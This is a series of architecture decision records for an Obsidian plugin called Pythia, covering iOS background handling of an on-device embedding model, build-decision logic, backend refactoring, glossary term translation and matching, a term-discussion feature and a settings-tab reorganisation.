- **The stored model id is a choice, never a variant.** `mergeSettings` validated `embeddingModelId` against every id, the variant included; it now uses `SELECTABLE_EMBEDDING_MODEL_IDS`, so a hand-edited or mis-written variant falls back to the default instead of moving the desktop onto it with no matching dropdown option (principle 1).
- **Loading the model is its own state.** The status read "Building… 0 of 0 notes" through the whole model download and load — the longest, and on a phone the most memory-critical, part of a first build. A `loading` phase now covers it, and its headline names the download size.

**Guards.** `tests/rowProvenance.test.ts`: the Latin test, both policies, the desktop re-embedding a tagged row, the phone keeping the desktop's row (no ping-pong), tagged vs plain rows on write, Latin rows shared both ways, `updateNote`, and the conversation index end to end. `tests/vaultRagGuard.test.ts`: a complete index under a blocking guard reports `paused` with its count and *Build now* offered; a pending model load reports `loading`. `tests/persistence.test.ts`: a stored variant id falls back. `tests/indexStatus.test.ts`: every state including `loading` has its own headline. Each guard was checked by reverting its fix and watching it fail.

**Consequences.** A desktop re-embeds each non-Latin note or conversation a phone wrote, once. Nothing changes for Latin-script text, which remains shared without re-embedding.

---

### ADR-202 — Switching apps on iOS during indexing and afterwards

*2026-09-22*

**Context.** Nothing in Pythia reacted to Obsidian going to the background. iOS freezes a backgrounded app within seconds — JavaScript and the embedding Worker alike — and ends it outright when it needs the memory, largest apps first. Three consequences:

1. **Wall-clock timeouts.** The model-load deadline compared `Date.now()` with a start time, and each embed request armed a one-shot `setTimeout`. Six minutes away during a first download and the load "timed out" the instant Obsidian returned — a rejection `FallbackEmbeddingProvider` memoizes, so embedding stayed dead for the session.
2. **False pauses.** ADR-199's guard counted every build that never recorded an end. A build killed while Obsidian sat in the background counted like a crash, so two ordinary app switches during a first build paused automatic indexing.
3. **An idle model held ~400 MB.** After a build the loaded model stays resident whether anything is embedded or not — which makes Obsidian the app iOS ends first, and an ended app cold-starts on return: the "hard reload" this work began with, by another route.

**Decision.**

- **Deadlines count visible time only** (`services/embedding/host/visibleClock.ts`). `VisibleClock.elapsed()` stops while hidden; `timeout()` polls it, because a one-shot timer cannot be paused and fires overdue on resume. Both providers' load deadline and request timeouts use it; a test fails if either goes back to `Date.now() - started` or a `clearTimeout(x.timeout)`.
- **A background death is not a crash.** The marker gains `background`, set while Obsidian is hidden during a build (`VaultRagService.onBackground` → `BuildGuard.markBackground`). `foregroundDeaths` does not count the latest attempt when it died backgrounded, and `markBuildStarted` carries only foreground deaths forward — so any number of iOS background kills never pauses a build, while two foreground crashes still do, even with background kills between them.
- **A phone releases the idle model and preloads it ahead of need** (`services/embedding/residency.ts`). `ResidentProvider` wraps the provider and records whether it is loaded (successfully — a failed out-of-memory load is never "released" and so never silently retried), whether an embed is in flight, and when it was last used. `EmbeddingResidency` releases on hide and after `IDLE_RELEASE_MS` (3 min) without use — never under a build or an in-flight embed — and preloads a model **it** released when Obsidian returns and when the chat input gets focus. A model that never loaded is never preloaded: that would be a download nobody asked for. The desktop never releases. Reload from cache measured 0.7 s on the iPhone, which typing hides.
- **One `visibilitychange` handler** (`installEmbeddingResidency`, through `registerDomEvent`) feeds all three: the clock, the guard and the release.

**Not measured yet.** The release's effect on how often iOS ends Obsidian in the background is argued from jetsam's largest-first order, not measured on the device. Worth checking with the phone attached before merging: footprint after hide, and a cold vs warm return after opening a memory-heavy app.

**Guards.** `tests/embeddingResidency.test.ts`: the visible clock (frozen while hidden; no overdue fire on return; cancel), the source guard on both providers, the background rule (strict parse; excused vs counted deaths; ten background kills never pause; two foreground crashes still do), and the residency (release on hide, preload on return, never under a build or embed, never a never-loaded or failed model, idle release at exactly 3 min, use resets it, the input preloads only a released model, the desktop never releases). `tests/vaultRagGuard.test.ts`: a running build's marker toggles with visibility and clears at the end. Each rule was checked by reverting it.

### ADR-203 — Whether a build runs is a decision, not six flags

*2026-09-22*

**Context.** A senior review of the ADR-199..202 work (the iOS reload investigation and everything that came out of it) read the code back rather than the symptom. The head of `VaultRagService.refresh` had accumulated six interacting inputs — `force`, `manual`, `clear`, a complete index, the crash-loop guard and the previous attempt's failure — written as a run of early returns, and two defects were living in exactly that tangle. Three more came from the same work.

1. **One failed load became "the last 2 builds died" (#358).** `FallbackEmbeddingProvider` memoizes its rejection for the session — deliberately, so an out-of-memory load is not hammered. But every subsequent send re-entered `refresh`, which called `guard.start()` (another interrupted-build marker), awaited the memoized rejection, failed in a millisecond and, on out of memory, kept the marker. Three sends after ONE out-of-memory load reported "the last 2 builds ended without finishing" and paused automatic indexing. The pause is ADR-199's protection against a crash loop; here it fired on a single failure that never crashed anything.
2. **A phone dropped the edits made before its first send (#360).** `applyChanges` buffers edits while the index is not hydrated (ADR-184) and the build replays them at the end. But the UI-thread backend — every phone — takes a short-circuit when the index is already complete: hydrate, report ready, return. That return skipped the replay, so a note edited between launch and the first send kept its old vector until it happened to be edited again after a build. Off the phone a full `sync` re-reads every note, which hid it.
3. **A manual build reloaded a healthy model (#359).** #357's retry reset the provider whenever the last attempt had failed — including a build that failed *after* a good load (five bad embeds, a failed write). On the desktop that terminates the Worker and reparses the model for nothing.
4. **The status line re-read the whole index to see 64 bytes (#361).** `status()` falls back to the file header when the session has not built; `IndexStore.read()` returns the entire binary (~19 MB at the 5 000-note cap) and the settings row asks on every change event.
5. **A sync's edges were invisible to the residency (#362).** ADR-202 asks `vaultRag.isBuilding()` before releasing a phone's idle model, which says nothing about the related-conversations sync. Its embed loop is safe on its own — one await per conversation, so the in-flight count never reaches zero at a macrotask boundary, and `visibilitychange` can only run at one — but the file read that opens a sync and the write that closes it are such boundaries, with the model needed on the far side of both.

**Decision.**

- **The decision is pure and tested as a table** (`services/embedding/buildDecision.ts`). `decideBuild(request, facts)` answers `{ run: false, blocked }` or `{ run: true, reloadProvider }`; `refresh` reads the answer and performs it. Each blocked reason keeps its reasoning next to the branch that returns it, where a table test can hold it.
- **An automatic build does not retry a load that failed in this session.** The provider has memoized the rejection, so the retry can only fail — and each attempt left another marker. No `Notice` and no marker: the status line already names the failure and "Build now". A manual build (which resets the provider) or a new session clears it. This subsumes the out-of-memory case and the offline one, which had the same shape.
- **The provider is reset only after a failed LOAD.** The failure phase records which half failed (`loadFailed`), so a build that failed with a good model keeps it.
- **The UI-thread short-circuit replays the buffered edits** before it returns — that return is the phone's normal path, so it is where the replay has to happen.
- **The index header is remembered between status reads**, and dropped whenever this session could have changed the file (a build starting or ending, a targeted batch, a model change). A read that threw caches nothing.
- **`ConversationIndexService.isSyncing()`**, OR-ed into the residency's `building`.

**Also.** A corrupt stored index now says so in the log instead of silently re-embedding the vault (principle 2); the idle timer is armed on a phone only, where something can actually be released; `VisibleClock.timeout` floors its poll interval at 50 ms so a zero deadline cannot spin.

**Guards.** `tests/buildDecision.test.ts` is the table: what stops a build (busy · complete · paused · a failed load) and when the provider is reloaded. `tests/vaultIndexRecovery.test.ts` drives the service: one failed load stays one failed load across three sends and does not hammer the provider, Build now still retries, the phone's short-circuit replays buffered edits exactly once, and the status file is read once but re-read after a build. `tests/ConversationIndexService.test.ts` holds the sync's edges; `tests/embeddingResidency.test.ts` the mobile-only timer. Each fix was reverted to confirm its test fails.

**A second pass, through the provider chain (#363–#365).**

- **A load in flight is owned.** `FallbackEmbeddingProvider` engages a backend only once it is ready, which meant `unload()` had nothing to unload during the first download: the chain ran on, and `engage()` parked the finished model on a provider the plugin had already dropped — unreachable memory for the life of the process. It now carries a generation. `unload()` moves it on and unloads every backend the current load has built; `engage()` releases a backend from an older generation and fails that load. Both providers stop their ready poll when their generation moves (it used to retry against a terminated backend for the rest of the five-minute deadline) and clear the load error, which `unload()` had kept — so a later `ready()` was rejected instantly by a backend that no longer existed.
- **The frame answers its host only**, matching the check the host already makes in the other direction.

The first of these is reachable by changing the model mid-download and by `onunload` — a plugin update or reload inside the running app, which is what the device did right before the out-of-memory of #357. Obsidian's page survives an in-app plugin reload; so did the orphaned model.

**Not measured.** ADR-202's own "not measured yet" still stands — nothing here changes what the phone does with memory, only when it decides to try, and whether it can let go. Whether #363 was a *contributing* cause of the reported out-of-memory is argued from the code path, not measured: it would take a plugin reload mid-download with the phone attached.

### ADR-204 — One postMessage client, two ways to mount a model

*2026-09-22*

**Context.** `WorkerEmbeddingProvider` and `IframeEmbeddingProvider` were the same class twice. Both held the `Pending` map, the request/response protocol, the ping-proven ready poll, the two timeouts and the teardown; they differed in how the backend is started (a Worker from a blob or resource URL vs a hidden `srcdoc` iframe), in one error string, and in `isOffThread()`. Roughly 120 of each file's 165 lines were the same lines.

That is principle 4 ("one implementation per interaction"), and #363 is what it costs: a model that finished loading after `unload()` was engaged on a provider nobody held, and the fix — a generation, a stopped ready poll, a cleared load error — had to be written twice, correctly, in two files. The next such fix would be written twice again, and the copy that quietly misses it is the iframe, because **no unit test can reach it**: it needs a real Obsidian window, which is why its own header had said "runtime-only" since ADR-119.

**Decision.** `services/embedding/host/postMessageBackend.ts` holds `PostMessageEmbeddingProvider`: everything about the conversation with a backend. A subclass supplies three things — `mount()`, which starts the backend and returns a `BackendChannel` (`send`, `close`); `label`, the name it gives itself in an error; and `isOffThread()`. `WorkerEmbeddingProvider` drops to 68 lines, `IframeEmbeddingProvider` to 59; 282 lines of duplication become 69.

Two consequences beyond the line count:

- **The protocol is testable for the first time.** Against a fake channel it is ordinary code, so `tests/postMessageBackend.test.ts` now pins what the two runtime-only files used to assert only by being read: ready waits for a ping, an empty batch sends nothing, a stray reply is ignored, a backend error comes back named, a throwing send fails its request rather than waiting out the timeout, and all of #363 — the poll stops on unload, a backend that finishes mounting afterwards is closed, the load error does not survive an unload. Each was checked by reverting it.
- **`mount()` carries a rule.** The channel it returns may arrive after `unload()`; the base closes it in that case, so `mount` must not leave anything reachable only from its own local scope. That is #363's lesson stated where the next backend will read it.

**What did not change.** The wire protocol, the timeouts, the fallback order, and the iframe's origin/source checks. Two error strings did: the iframe's load timeout now names the iframe rather than "the model", and each backend's request errors are prefixed with its own label — both better for a report that has to say which backend failed.

**Not done.** The backend chain still constructs these eagerly in order; nothing here changes the fallback. `frame/model.ts` keeps its own `ModelLoadProgress` type — it is inside the embedding bundle, and crossing that boundary for a four-field type is not worth it.

### ADR-205 — `main.ts` holds wiring; anything with a rule moves out behind a host seam

*2026-09-22*

**Context.** `main.ts` reached exactly 600 lines — `DEFAULT_MAX` in `scripts/check-file-size.mjs` (ADR-097). The ratchet fails at 601, so the next line anyone added would have forced an unplanned split, decided under the pressure of a red build rather than on its merits. The file had drifted back into holding three substantial blocks: the whole on-device embedding surface (provider lifecycle, model identity, both index services, the warm, the vault-RAG facades — the largest), the vault watcher, and the `obsidian://pythia` handler.

Size was the trigger, not the problem. The problem is that **`main.ts` is excluded from coverage by design** (`vitest.config.ts`), for a good reason: it is a `Plugin` subclass whose job is to call Obsidian. Every rule that drifted into it was therefore a rule nothing could fail on. Three of them were load-bearing: "a model change tears down both index services", "a path is either changed or deleted, never both", "every deep-link failure says something".

**Decision.**

- **The entry point wires; it does not decide.** `onload` may construct, register and delegate. A branch, a guard, a validation or a cache rule belongs in a module with a test. Three moved out:
  - `services/embedding/EmbeddingHub.ts` — the shared provider and its cache-and-invalidate rule, `activeModelId()` (still the ONE reader of `settings.embeddingModelId` outside the settings control, ADR-199/200), the related query with the model's measured floor and the screenful cap (ADR-169), the warm, and the vault-RAG lifecycle facades.
  - `services/vaultWatcher.ts` — `VaultChangeBatch` (Obsidian-free) plus `registerVaultWatcher` for the listeners.
  - `services/deepLink.ts` — `handleDeepLink`, the routing and the messages.
- **The seam is a structural host interface, not the plugin.** Each module takes an object describing what it needs from Obsidian — `EmbeddingHubHost`, `VaultWatcherHost`, `DeepLinkHost` — which a test satisfies with a plain object. This is the shape `installEmbeddingResidency` (ADR-202) and `ui/vaultIndexStatusSetting.ts` (ADR-199) already use, and it is why `EmbeddingHub` imports no Obsidian runtime at all. Passing `plugin` would have moved the code without moving the testability, which is the failure mode this ADR exists to avoid: an extraction that only buys lines.
- **`VaultRagLike` is a structural type, not the class.** The hub owns vault RAG's lifecycle but never imports `VaultRagService` as a value; the plugin's `makeVaultRag` constructs it. `plugin.vaultRag` becomes a getter onto the hub, so no call site changed.
- **The plugin keeps thin facades** for the public API the settings tab, the sidebar and the tests call (`activeEmbeddingModelId`, `getRelatedConversations`, `getAutoContext`, `vaultIndexStatus`, `buildVaultIndexNow`, `reindexVault`, `onVaultIndexChange`, `prewarmEmbedding`, `invalidateRelatedService`) — the pattern ADR-103 / #121 established. Zero ripple outside `main.ts`.
- **A rule that arrives later lands in the hub, not in `onload`.** Merging `main` brought #362, which widened the residency's "something is running" test to cover the related-index sync as well as the vault build. On `main` that predicate sits in `main.ts` reaching across two plugin fields, and is therefore untested; in the hub both are private fields of the one object that owns them, and the merge resolution gave it its first test. That is the shape this ADR is arguing for, arriving on its own.
- **The ceiling is not raised.** `scripts/check-file-size.mjs` keeps `DEFAULT_MAX = 600` with no entry for `main.ts`; the file is 400 lines, and the ratchet only ever goes down.

**Behaviour is unchanged**, deliberately, including two pre-existing quirks left exactly as they were:

- A first `ensureProvider()` calls `vaultRag.reset()` before anything has been built. The early return needs an existing provider, so call #1 falls through the teardown block. It is idempotent (`service = null`, `phase = idle`, three flags, one status emit — all already true) and unreachable in a state where it would matter, since vault RAG gets its provider through this method. A guard would put a branch on a teardown path, and a teardown that sometimes skips is the failure the block exists to prevent.
- A rename whose new path is not markdown records the delete of the old path but does not schedule a flush: `markChanged` returns on the extension check before `flush()`. The case that occurs is `note.md` → `note.txt`, so **the old path genuinely was indexed** and its row goes stale until the next vault event fires a flush. `inScopeNow` filters retrieval results by folder scope and `pythia: false`, not by existence, so a stale path can occupy one of the ~5 auto-retrieval slots; `ContextBuilder` then gets `null` from `getAbstractFileByPath`, contributes nothing and files it under `missingNotes`, which for an auto note reaches the debug log rather than a `Notice` (ADR-183). Nothing wrong reaches the model — the cost is a wasted slot for the width of the window. Worth fixing on its own (flush unconditionally on rename); not worth smuggling into a behaviour-preserving extraction.

**Guards.** `tests/embeddingHub.test.ts` (25), `tests/vaultWatcher.test.ts` (18), `tests/deepLink.test.ts` (13). 29 mutations applied across the three modules — every claim above broken one at a time — and all 29 killed; two survived the first pass and both were flaws in the new tests (a warm that stopped at its index guard before it could have shown a notice, and a cap asserted as a constant rather than observed on a result list). `tests/embeddingModelRule.test.ts` follows the one-reader rule to its new home and its regex now also catches the `settings().embeddingModelId` getter form, which the field-only pattern would have missed.

### ADR-206 — A term's equivalent in another language is asked for, not waited for

*2026-09-22*

**Context.** A German term defined from an English answer — `Kartellrecht`, glossed in a passage that also says "cartel law" throughout — marked the German word and left the English one plain. The mechanism was never the problem: ADR-149 already registers every `translations` entry as a surface form in the same alternation as an alias (`buildTermIndex`), and the painter has no rule that would skip the phrase. The entry simply held no `term_en`.

It held none because of the scope rule in the lookup prompt: *"the term's equivalent in any OTHER language **the passage uses** … Leave the line empty if the passage is monolingual."* A passage of English prose with one German word in parentheses reads as monolingual English, with the term as the foreign body — and the far more common case reads that way too: an all-German answer, the term defined, the conversation switched to English three turns later. A cross-language form was something that happened by accident.

The rule was not arbitrary. A translation is marked in *every* conversation from then on, so a careless `Zähler → counter` underlines the word "counter" in every English answer forever. ADR-149 bought precision by narrowing scope. This ADR keeps the precision and pays for it with a quality bar instead.

**Decision.**

- **The lookup asks for English and for the conversation's own language, whatever the passage contains.** `translationTargets` resolves the pair; "give them even when the passage is monolingual" replaces the scope rule. English always, because it is the language a vault's second reader is most likely to use and the one an answer drifts into.
- **The guard moves from scope to quality**, stated in the prompt at both call sites: an established, domain-specific equivalent only — never a coinage, never a description, never a common everyday word that would match unrelated sentences — and a language left out entirely when the term travels unchanged (a proper noun, a product name, an acronym) or has no single accepted equivalent. "cartel law" passes; "counter" does not.
- **The translation call backfills what the lookup could not know.** Opening an anchor in a language the entry is not written in already pays for a model call (ADR-166). It now carries `TERM:` alongside `DEFINITION:` and records the answer as `term_<lang>`, in the same `processFrontMatter` write that caches the definition. No extra request, and it fills exactly the language the reader is actually reading in — so entries written before this ADR acquire their forms as they get used, rather than needing a migration.
- **A person is never asked.** A name is not translated, so `translateDefinition` keeps its pre-ADR-206 shape — reply with the translation only — when no term is named. Asking could only produce an invented one.
- **A recorded form is never overwritten and never goes stale.** `applyTranslation` writes `term_<lang>` only when the note has none, and the staleness sweep that drops every `definition_<lang>` on a reworded definition leaves the forms alone: a word does not expire when the prose around it is edited, and the one in the note may have been corrected by hand — which is the whole promise of a property (ADR-149/150). `newTranslation` is the decision: it refuses a form equal to the term itself, one that repeats an alias or another translation, and any language the entry already answers for.
- **The new mark is drawn when the anchor closes.** A repaint unwraps every mark, including the one the open anchor hangs from, so `GlossaryController` records the debt and pays it on the next real close — or immediately when nothing is open. The one close that must not repaint is the one inside `toggleAnchor` that precedes opening another anchor, because the caller is still holding the mark it is about to insert after.

**Two files split** rather than grow past ADR-097's 600 lines, each along a seam that was already there: `services/glossaryReply.ts` (the lookup's reply parsers, out of `messageUtils.ts`) and `services/glossaryPrompts.ts` (the four glossary prompts as pure builders, out of `BaseProvider.ts` — the shape `titlePrompts.ts` already uses). `BaseProvider` 588 → 486. The move is what made the prompt wording assertable without a provider.

**One cleaner for every surface form.** `cleanSurfaceForm` was three near-copies — the variants loop had one, the translations loop had a shorter one that never rejected a placeholder, and ADR-206's term needed a third. `en: none` was a storable surface form until this merge (principle 4). It also strips a trailing `*`, which the leading class always did: a model that writes `*Zählern*` left an asterisk welded to the form, and a form that ends in one can never match.

**Guards.** `tests/glossaryReply.test.ts` (new, 21 — the parsers moved out of `tests/messageUtils.test.ts` plus 9 for the translation reply, including every rejection above), `tests/glossaryNotes.test.ts` (+3 on `applyTranslation` and `newTranslation`), `tests/BaseProvider.test.ts` (+4 on what the prompts ask for, one of which fails if ADR-149's scope sentence returns). 1716 tests across 117 files.

**Follow-up: a form split across inline formatting.** Matching was per text node, so `*cartel* law` did not match. This ADR left it, reasoning it was rare; it is not — German compounds make the multi-word English side the normal case rather than an edge one, so the exposure lands squarely on the half of the glossary this ADR just filled. Fixed in ADR-207.

### ADR-207 — A term is matched across the whole body, and its words may be joined any way

*2026-09-22*

**Context.** ADR-206 made a German term record its English equivalent. That equivalent is almost always two words, because German merges what English separates: `Kartellrecht` → `cartel law`, `Wettbewerbsrecht` → `competition law`, `Preisabsprache` → `price fixing`. So on the English side of a German vault's glossary, **a multi-word form is the rule, not the edge case** — and the matcher held those two words together with a literal space inside a regex run against one text node at a time. Both halves of that are wrong for a phrase:

- **A literal space** is one of several ways the same compound is written. A soft line break in the source lands in the rendered text node as `\n`; the hyphenated spelling (`cartel-law`) is the same term; two spaces is a typo nobody sees.
- **One text node at a time** means any inline boundary inside the phrase hides it: `**Cartel** law`, or a phrase that overlaps the end of a favorite or fork mark. The German term, being one word, never splits — so the failure lands entirely on the side where multi-word forms are the norm. It was easy to dismiss as rare by picturing English terms in English prose; it is not rare in the vault this feature exists for.

**Decision.**

- **The gap between two words of a form matches any run of whitespace or a hyphen.** `buildTermIndex` escapes each surface form and then replaces its spaces with `[\s‐‑-]+`. A single-word term is untouched — the boundary lookarounds still refuse `Zählerstand` for `Zähler`, which is the German compounding case and is answered by stored variants (ADR-137), never by loosening the boundary.
- **`surfaceKey` is the key a matched form resolves under**, and it folds exactly what the matcher was allowed to vary. This is not decoration: the moment the alternation accepts `cartel-law` for the form `cartel law`, the matched text stops being a key `canonical` holds, and the mark gets a `data-term` no entry answers for — a mark that does nothing when tapped, with no error anywhere (principle 2). It is deliberately coarser than `normalizeTerm`, and used only for this resolution; everywhere else a term is stored and compared as written.
- **`repaintTerms` matches over the whole body's text, not node by node.** One `collectTextNodes` gives the concatenated text; the alternation runs against it once; each hit becomes a Range and is painted by `paintRange`, which has split boundary-crossing selections into one wrapper per node since favorites shipped. A phrase broken by `<strong>` becomes two `<pythia-term>` fragments carrying the same `data-term`, and either one opens the entry.
- **A skipped region is masked, not omitted.** Text inside `code`, `pre`, `a`, a citation chip or another term mark is replaced with a `￿` filler of the same length. Omitting it would let a match span the gap and paint over a link; masking keeps every offset true to the real text while making a match across the region impossible, because no term contains a noncharacter.
- **Every hit is located before any is painted, and the node list is rebuilt per paint.** Wrapping splits the node it touches and invalidates the list — but it never changes the text, so the offsets stay valid and only the mapping has to be redone. The alternative, painting from a stale list, depends on exactly how `Range.surroundContents` splits a text node, which is not something to rely on.

**What this does not change.** Marks still nest under ADR-157's rule (only term-inside-term is refused), terms still paint last, and `repaintTerms` is still idempotent — now including the split case. `findRange`, `computeOccurrenceIndex` and `paintRange` are untouched; the new `rangeFromOffsets` is `findRange`'s own mapping, lifted so both callers share it.

**Guards.** `tests/termPainter.test.ts` +7 (a phrase split by emphasis, by a soft line break, spelled with a hyphen, overlapping a favorite; a match refused across a code span; offsets still true after an earlier paint; idempotence while split) and `tests/glossary.test.ts` +5 (each spelling matched, `cartellaw` and `cartel or law` still refused, every spelling resolving to the one entry, a single-word term not loosened, `surfaceKey`'s fold). Three mutations applied — a literal space in the alternation, `canonicalTerm` back to `normalizeTerm`, no masking — and all three killed, by 3, 2 and 2 tests.

### ADR-208 — A mute definition has two exits: name the sense, or go and discuss it

*2026-09-22*

**Context.** A glossary definition is sometimes *mute* — it comes back and says nothing. Reported as two distinct failures, and they are not the same problem:

- **Correct but useless.** It restates the term at the level the reader already had. This is partly by design: the prompt asks for two or three ISO-704 sentences on a 420-token budget, and a real concept does not fit there. No prompt change fixes it, because the missing thing is not in the model's first answer — it is in the questions the reader has not asked yet.
- **The wrong sense.** It gives the general meaning where the passage meant a specific one. This one is cheap: the reader knows which sense they meant, and one sentence of theirs is worth more than any amount of re-prompting.

The glossary already had one repair for both — regenerate, which re-asks the same question and reliably gets the same answer.

**Decision — two exits, sized to the two problems.**

**1. "Other sense" (the cheap half).** A one-line field in the anchor. What the reader types is appended to the lookup prompt as a correction, after the format rules, and the model is told that if the passage does not support that sense it must define the named sense anyway and say how the passage differs — never silently define a third thing. The hint is **not stored**: it shapes one lookup and is gone, like ADR-177's one-shot template layer. A person takes no hint — a name has the one sense the passage gives it.

**2. "Discuss" (the expensive half).** Opens a conversation about the term, and a later command distils it back into the note.

- **It is a fork of an *entry*, not of a conversation.** A term note is met in several conversations (ADR-150), so there is no single source to branch from. What the discussion needs is the note and the sentence the reader was stuck on.
- **The note travels as an attached note**, not as prompt text. It is a vault note, so `ContextBuilder` already puts it in front of the model, the reference row already shows it as a pill, and an edit to the definition reaches the next turn with no bookkeeping of ours. Copying its text into a message would freeze it and duplicate machinery that exists. The passage rides in `forkedFromSelection`, whose framing — "the thing the first question points at" — is exactly its role here even though nothing was forked.
- **The composer is prefilled, never sent.** The reader edits it into the question they actually have. An empty conversation would make them restate what they just tapped; sending it for them would spend a turn on our guess.
- **`theme` is pinned to the term** (ADR-150) rather than left to follow the conversation name, which the titler rewrites after the first exchange. The consequence is deliberate and visible: other terms defined while working this one out file under its deck, which is where they belong.

**3. The write-back lands in its own section, and never in the definition.** `## Discussion` at the end of the note body, after the context blockquotes.

- **The two answer different questions.** A definition is terminological — short, substitutable, ISO 704 — and is exactly the field a re-lookup is allowed to replace. The discussion is the reader's own understanding, and only another discussion may overwrite it. Putting the discussion in `definition` would also invalidate every cached translation (ADR-166) and make a model re-lookup able to destroy work the reader did.
- **The heading is English**, like `Forms:` and `Translations:` before it (ADR-149): a key an external reader finds without per-vault configuration, not prose. A real `##` heading rather than a labelled line because what follows is paragraphs, and because Obsidian can then link to `[[Kartellrecht#Discussion]]`.
- **It comes last**, so everything above parses exactly as it did before the section existed and a note from an older build needs no migration — no heading means no discussion. Everything after the heading is the reader's, so a `>` quote or a heading inside it is never re-read as a context or as a second section.
- **A re-lookup carries no discussion and must never drop the one on disk**; a second discussion **replaces** the first, because it distils the same understanding as it now stands rather than adding to it. The conversations stay reachable through the theme.
- **`saveDiscussion` hydrates before it writes.** Passing a bare `{ term, discussion }` would be a data-loss bug, not a shortcut: `mergeEntry` protects a definition only when its source is `manual`, so on a model-written entry an empty incoming definition would replace the real one.

**4. The summary is its own prompt, not `generateSummary`.** That prompt summarizes a *conversation*; a conversation forked from a term wanders — into examples, adjacent terms, the reader's own case — all of it worth keeping in the conversation and none of it in the note. `termDiscussionPrompt` asks one question instead: what does the reader now understand about this term that the definition does not say. It shares `SUMMARY_RULES`' shape (substance, never the session, plain prose) because a note read months later cannot use "as discussed above", and it is told to reply with nothing rather than pad — which `saveDiscussion` then refuses and reports, so `""` is never a silent no-op (ADR-158).

It runs on the **conversation's** model, the fourth utility call to do so after the three summary calls and for their reason: it reads a whole conversation. Which also means it meets reasoning models and their leading thinking blocks, and depends on `callUtility` collecting every text block.

**5. The request is the confirmation.** No proposal card, unlike a rewrite (ADR-178), because the write lands in a section that holds nothing but earlier runs of this same command — not in the user's own prose. That reasoning would not survive letting it revise the definition, which is why it does not.

**`Conversation.glossaryTerm` is validated where it enters** (`sanitizeConversationFields`, principle 1): it decides whether the header offers to write into a vault note and which one, so a malformed value from `data.json` is dropped rather than carried.

**One file split** to stay under ADR-097's ratchet, along the seam that was already wrong: `ui/termDiscussion.ts` takes the write out of `HeaderController`, which owns a menu row and not a vault write — and which is the one file in the UI layer where a rule of this kind cannot be tested, because it needs a mounted view (604 → 585 lines). The seam is structural (`TermDiscussionHost`), so a test satisfies it with a plain object; the shape ADR-205 used for the embedding hub.

**Reviewed after the fact, and it had already failed once.** `save` rebuilds the on-disk entry with `entryFromFrontmatter` before merging a fresh lookup into it, and that function read `definition` and `contexts` out of the body but not `discussion` — so every re-lookup silently deleted the section (#375). The tests above passed throughout, because they exercised `mergeEntry` with an `existing` built by hand rather than the one `save` actually produces. **A merge rule is only as good as the object it merges into**, and a test that builds that object itself is testing the rule, not the path. Two tests now run render → parse → `entryFromFrontmatter` → `mergeEntry` end to end. The same review corrected the summary's budget (700 → 1024, ADR-141's rule applied to the call that quotes it), the end a long discussion is truncated from, and an error message naming the wrong failure (#376–#378).

**Guards.** `tests/termDiscussion.test.ts` (new, 7 — the entry gone, the discussion empty, the call failing, the progress notice dismissed on every path, the hydrate that stops an empty definition being reported as news), `tests/glossaryNotes.test.ts` +7 (round-trip, an old note, quotes and headings inside the discussion, surviving a re-lookup, replaced not appended, the definition's own protection), `tests/glossaryAnchor.test.ts` +4, `tests/BaseProvider.test.ts` +4, `tests/persistenceSanitize.test.ts` +3. Five mutations applied — a re-lookup dropping the discussion, contexts parsed out of it, no hydrate, the progress notice left open on failure, blur firing the lookup — and all five killed.

**Addendum (same day): the discussion is shown in the anchor.** Writing it and never surfacing it made the feature pay off only in the note — the reader met the term again and got the same gloss that was mute the first time. It renders under the definition, because it answers the next question rather than the first one, and **in full**: ADR-189 removed the fold from the fork and merge anchors, and the prompt contract is what keeps this short. **It is not translated**, unlike the definition: a definition arrives in whatever language the first lookup produced, which is why ADR-166 translates it for the reader, whereas a discussion is prose from a conversation the reader drove and is already in a language they chose. When that is not the language the anchor is showing, the label says so — the courtesy the meta row's `translated from DE` already pays — rather than the text changing under them. The block shares `.p-term-anchor-label` and `.p-term-anchor-body` rather than restating them (ADR-142's lesson).

**Not done: the definition is still not revised by the discussion.** The most valuable thing a discussion could produce is a better definition, and this ADR deliberately does not write one — that field is protected, and an automatic rewrite of it would need the proposal card this flow does without. Recorded as a deferred decision.
### ADR-209 — The settings tab is organised by scope: what a conversation can override, and what it cannot

*2026-09-23*

**Context.** The settings tab had grown to ~42 controls under 11 headings in one linear scroll, and `settings.ts` sat exactly on its ratchet ceiling (528 lines), whose own comment had been asking for a split since ADR-097. Size was the trigger; the arrangement was the problem. Five things were wrong with it, and one was a defect rather than a matter of taste:

1. **Two rows were mis-parented.** `customInstructions` and "Debug mode" were emitted *after* `renderEmbeddingSettings`, which creates its own two headings — so on screen both read as vault-context settings. Nothing in the code said "this section ends here", because a section was a bare `createEl("h3")` with no scope of any kind.
2. **The glossary's three rows had no heading at all**, rendered inside "Vault folders", so they read as folder settings.
3. **"Defaults" was a one-row section placed after the three sections it governed.** Anthropic, OpenAI and Mistral each got a heading with a key row and a model row, and the row that decided which of them mattered — `defaultProvider` — arrived below all three.
4. **"Behaviour" and "Features" were dumping grounds.** Ten unrelated rows sat under the first: resume mode, token caps, temperature, the history limit, the archive folder, the attached-notes budget, the output language. Every setting is behaviour; every setting is a feature. A heading nobody can write a sentence for is where rows go when nobody decided where they belonged.
5. **Two heading mechanisms.** Raw `createEl("h3")` in `settings.ts`, Obsidian's `setHeading()` in `embeddingSettings.ts`. They do not render alike, so one idea had two visual tiers.

Underneath all five: the tab grouped by *what a setting is made of* (a provider, a folder, a number) rather than by *what a user came to answer*. "Vault folders" is the clearest case — it grouped by value type, which is exactly why `archiveFolder` had to be exiled into "Behaviour" beside the toggle that uses it.

**Decision — one axis: scope.** The rows were already of three kinds in the code and the UI said none of it. Credentials, which no conversation can change; **defaults a conversation inherits and can override**; and global rules it cannot. That second/third split is principle 6 ("inherited stays inherited") — enforced in `ConversationSettingsModal`, in `ui/instructionState.ts`, in the header's `.is-pinned` tint, and invisible in the tab. It is now the primary axis, because it is the one grouping the codebase already believes in and therefore the one that will not drift.

Eight sections, in this order — **the order is the architecture**, from what Pythia needs to work at all, through what a new conversation inherits, to what applies to every answer, to machinery nobody touches twice:

| Section | Remit | Rows |
|---|---|---|
| **Connections** | can Pythia reach anything | the four keys, each saying whether a key is actually selected |
| **New conversations** | what a fresh conversation starts with | provider · model · effort · temperature · max tokens · answer language · resume mode · research mode |
| **While answering** | every answer, every conversation | custom instructions · auto-search · results per query · attached-notes warning · inject active note · show cost |
| **Prompt optimizer** | the ✦ rewrite | template · framework · model suggestion |
| **On-device semantic search** + **Vault context** | unchanged (ADR-199) | the block whose intro the rest of the tab now imitates |
| **Notes Pythia writes** | what you go on to read and edit | templates folder · default notes folder · inbox note · **Glossary** subsection |
